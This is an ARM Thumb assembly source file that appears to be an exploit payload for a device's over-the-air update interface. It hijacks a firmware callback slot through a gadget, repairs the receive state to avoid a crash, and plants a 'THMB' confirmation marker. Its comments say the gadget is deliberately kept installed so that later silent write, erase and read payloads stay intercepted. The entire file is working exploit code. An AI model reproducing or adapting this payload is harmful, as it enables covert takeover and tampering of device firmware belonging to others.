.syntax unified
.thumb
.thumb_func
.global _start

/* Install-chain confirmation payload, Thumb entry (live odd-pointer
 * layout; host prefix "e0 00 00").  Mirrors the ARM ota-v2-armprobe.S
 * but is position-independent (no literal pool) because the routine
 * runs 2 (mod 4) off its link address.
 *
 * 1. Fix the receive cursor (state->dest = P + 0x7F0) so the forwarded
 *    request's decode stages safely instead of onto the callback slot.
 * 2. Write "THMB" into the 22-byte device-info reply source.
 * 3. Forward the appended 20-byte request by calling the stock
 *    callback 0x82EE5 directly.  The callback slot KEEPS holding the
 *    gadget, so the silent write/erase/read payloads that follow are
 *    still intercepted.  (ota-v2-tharmprobe.S additionally restores the
 *    stock callback: use that one for one-shot proofs, not here.)
 *
 * Entry: r3 = value pointer; the event is at sp + 32 after the push.
 */
_start:
    push    {r4, r5, r6, r7, lr}
    /* r4 = 0x00405E2C (receive state pointer global) */
    movs    r4, #0x40
    lsls    r4, r4, #8
    adds    r4, #0x5E
    lsls    r4, r4, #8
    adds    r4, #0x2C
    ldr     r4, [r4]
    /* r5 = P from 0x00405E28 */
    movs    r5, #0x40
    lsls    r5, r5, #8
    adds    r5, #0x5E
    lsls    r5, r5, #8
    adds    r5, #0x28
    ldr     r5, [r5]
    movs    r6, #0x7F
    lsls    r6, r6, #4              /* 0x7F0                         */
    adds    r5, r6
    str     r5, [r4, #0x14]         /* state->dest = P + 0x7F0        */
    /* r6 = 0x00405E10 (reply marker source) */
    movs    r6, #0x40
    lsls    r6, r6, #8
    adds    r6, #0x5E
    lsls    r6, r6, #8
    adds    r6, #0x10
    /* r7 = "THMB" little-endian = 0x424D4854 (MSB first) */
    movs    r7, #0x42
    lsls    r7, r7, #8
    adds    r7, #0x4D
    lsls    r7, r7, #8
    adds    r7, #0x48
    lsls    r7, r7, #8
    adds    r7, #0x54
    str     r7, [r6, #0]
    /* r5 = 0x00082EE5 (stock callback, Thumb entry): 08 -> 082E -> 082EE5 */
    movs    r5, #0x08
    lsls    r5, r5, #8
    adds    r5, #0x2E
    lsls    r5, r5, #8
    adds    r5, #0xE5
    /* event patch: event = sp + 32; data = value + packet; len = 20 */
    add     r4, sp, #32
    movs    r1, r3
    adds    r1, #0                  /* patched: +packet offset        */
    adds    r1, #0                  /* spare (stays #0)               */
    str     r1, [r4, #16]
    movs    r2, #20
    strh    r2, [r4, #12]
    movs    r0, r4
    blx     r5                      /* stock callback (Thumb), direct */
    pop     {r4, r5, r6, r7, pc}
